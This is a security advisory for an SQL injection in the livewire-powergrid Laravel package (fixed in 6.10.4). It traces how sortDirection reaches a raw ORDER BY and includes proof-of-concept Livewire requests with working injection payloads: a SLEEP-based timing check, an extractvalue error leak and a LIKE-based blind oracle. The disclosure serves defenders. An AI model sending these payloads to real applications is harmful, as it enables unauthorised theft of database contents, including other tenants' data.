---
id: "ghsa-7fgc-3h6c-698r"
title: "GHSA-7fgc-3h6c-698r: livewire-powergrid: SQL injection via sortDirection in naturalSort queries"
aliases:
  - "GHSA-7fgc-3h6c-698r"
  - "CVE-2026-65971"
order: 79738874
ghsa:
  id: "GHSA-7fgc-3h6c-698r"
  severity: "HIGH"
  published: "2026-11-25T19:44:57Z"
  modified: "2026-11-25T19:44:57Z"
  ecosystems:
    - "Packagist"
  packages:
    - "power-components/livewire-powergrid"
  cwes:
    - "CWE-89"
---

# GHSA-7fgc-3h6c-698r: livewire-powergrid: SQL injection via sortDirection in naturalSort queries

| Field | Value |
| --- | --- |
| Advisory | GHSA-7fgc-3h6c-698r |
| Aliases | CVE-2026-65971 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:L` |
| Weaknesses | [CWE-89](https://cwe.mitre.org/data/definitions/89.html) |
| Published | 2026-11-25T19:44:57Z |
| Modified | 2026-11-25T19:44:57Z |
| Reviewed by GitHub | 2026-11-25T19:44:57Z |
| Published by NVD | 2026-11-11T22:17:28Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Packagist | power-components/livewire-powergrid | introduced 6.0.0, fixed 6.10.4 |  |

## Details

#### [Description]

The public Livewire property `sortDirection` is interpolated **verbatim** into a
raw SQL `ORDER BY` clause and is not restricted to `asc`/`desc`, allowing arbitrary
SQL injection through `POST /livewire/update`.

**Data flow**

- **Source** — `src/Concerns/Sorting.php`: `public string $sortDirection;` is a
  Livewire-bound property with no whitelist/validation (it is only assigned and
  flipped by `reverseSort()`), so it is fully attacker-controlled via the standard
  Livewire update endpoint.
- **Taint** — `src/DataSource/Processors/Database/Pipelines/ColumnRawQueries.php`,
  `resolvePlaceholders()`:
  ```php
  preg_replace_callback('/\{(\w+)\}/', fn ($m) => data_get($this->component, $m[1], ''), $sql);
  ```
  substitutes `{sortDirection}` with the raw property value.
- **Sink** — `src/DataSource/Support/Sql.php::getSortSqlByDriver()` builds the
  `naturalSort` expression, e.g. `"... {sortDirection}"` / `"CAST(...) {sortDirection}"`,
  which is passed to `orderByRaw()`. The tainted direction lands directly in the SQL
  string.

**Why the framework mitigation does not apply (the bypass)**

Normally the `Sorting` pipeline calls `orderBy(resolveSortField($sortField), $sortDirection)`,
and Laravel validates the direction (`Order direction must be "asc" or "desc".`).
Setting **`sortField=""`** makes the `Sorting` pipeline skip (`filled('')` is false),
so the validating `orderBy` never runs — but the `ColumnRawQueries` pipeline still
applies the `naturalSort` `orderByRaw` unconditionally with the attacker-controlled
`{sortDirection}`. The result is arbitrary SQL in the `ORDER BY`, bypassing Laravel's
direction validation entirely.

#### [Proof of Concept]

Lab: Laravel 11.53 + Livewire 3.8 + livewire-powergrid 6.10 + MariaDB, with a
PowerGrid table whose `name` column uses `->naturalSort(true)`.

Request (standard Livewire update; CSRF token taken from the page as any Livewire call):
```
POST /livewire/update
components[0].snapshot = <the PowerGrid component snapshot from the page>
components[0].updates  = {"sortField": "", "sortDirection": "asc, (SELECT SLEEP(3))"}
```

Observed results:

- **Error-based** (HTTP 500, `SQLSTATE[HY000] 1105`) — the injected subquery reaches
  the database verbatim:
  ```
  select * from `rooms` order by CAST(NULLIF(REGEXP_REPLACE(name, ...) ...) asc,
    (select extractvalue(1, concat(0x7e, (select secret from rooms limit 1)))) limit 3 offset 0
  ```
- **Blind time-based** (arbitrary data extraction):
  ```
  asc                                 -> 0.02s   (baseline)
  asc, (SELECT SLEEP(3))              -> 9.04s   (injection executes)
  asc, (SELECT SLEEP(3) WHERE (SELECT secret FROM rooms LIMIT 1) LIKE 'TOPSECRET%')  -> 9.03s  (TRUE — value leaks)
  ... LIKE 'ZZZ%'                     -> 0.02s   (FALSE — boolean oracle)
  ```

A parameterised PoC script is available and can be attached privately on request.

#### [Impact]

Any actor who can reach a PowerGrid table using `naturalSort` and control the
`sortDirection` property can read arbitrary data from the database (other tables,
password hashes, tokens) via a blind boolean/time-based oracle. Stacked queries are
blocked by the default PDO MySQL driver, so impact is read-oriented (confidentiality),
but complete for readable data. In multi-tenant/admin apps this enables full
cross-tenant data exfiltration.

## References

- WEB: <https://github.com/Power-Components/livewire-powergrid/security/advisories/GHSA-7fgc-3h6c-698r>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-65971>
- WEB: <https://github.com/Power-Components/livewire-powergrid/commit/13d047bf1637e82926e6914aa3ca0f29a4c9704a>
- PACKAGE: <https://github.com/Power-Components/livewire-powergrid>
- WEB: <https://github.com/Power-Components/livewire-powergrid/releases/tag/v6.10.4>
